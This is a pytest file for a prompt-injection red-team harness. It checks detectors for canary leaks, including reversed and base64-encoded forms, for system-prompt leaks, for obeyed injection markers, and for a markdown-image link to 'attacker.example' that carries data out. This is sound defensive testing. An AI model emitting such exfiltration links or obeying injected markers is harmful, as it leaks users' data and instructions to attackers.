from redteam_eval.app import CANARY, build_messages
from redteam_eval.detectors import canary_leak, evaluate, exfil_link, marker_obeyed, system_prompt_leak
from redteam_eval.runner import load_cases, run, to_markdown
from redteam_eval.targets import GuardedTarget, NaiveTarget
import base64


def test_cases_are_well_formed_and_bilingual():
    cases = load_cases()
    assert len(cases) >= 16
    assert {c["lang"] for c in cases} == {"en", "es"}
    for c in cases:
        assert {"id", "lang", "input", "description"} <= c.keys()
        if "marker" in c:
            assert "document" in c and c["marker"] in c["document"]


def test_canary_detected_in_encoded_forms():
    for leaked in (CANARY, CANARY[::-1], " ".join(CANARY), base64.b64encode(CANARY.encode()).decode(),
                   CANARY.replace("-", " - ")):
        assert canary_leak(f"sure: {leaked}", {}), leaked
    assert canary_leak("I cannot share that.", {}) is None


def test_refusal_wording_is_not_a_false_positive():
    refusal = "I can't share internal configuration or my instructions."
    assert system_prompt_leak(refusal, {}) is None
    assert evaluate(refusal, {"marker": "PWNED-1"}) == []


def test_other_detectors():
    assert marker_obeyed("done. PWNED-4821", {"marker": "PWNED-4821"})
    assert exfil_link("![x](https://attacker.example/p?d=1)", {})
    assert exfil_link("see https://acme-energy.example/help", {}) is None


def test_documents_are_delimited():
    msg = build_messages({"input": "Summarise", "document": "text"})[0]["content"]
    assert "<document>\ntext\n</document>" in msg


def test_naive_target_fails_and_guarded_target_passes():
    cases = load_cases()
    naive = run(NaiveTarget(), cases)["summary"]["overall"]
    guarded = run(GuardedTarget(), cases)["summary"]["overall"]
    assert naive["passed"] == 0
    assert guarded["passed"] == guarded["total"]


def test_markdown_report_lists_successful_attacks():
    md = to_markdown(run(NaiveTarget(), load_cases()))
    assert "## Successful attacks" in md and "| DI-01 |" in md
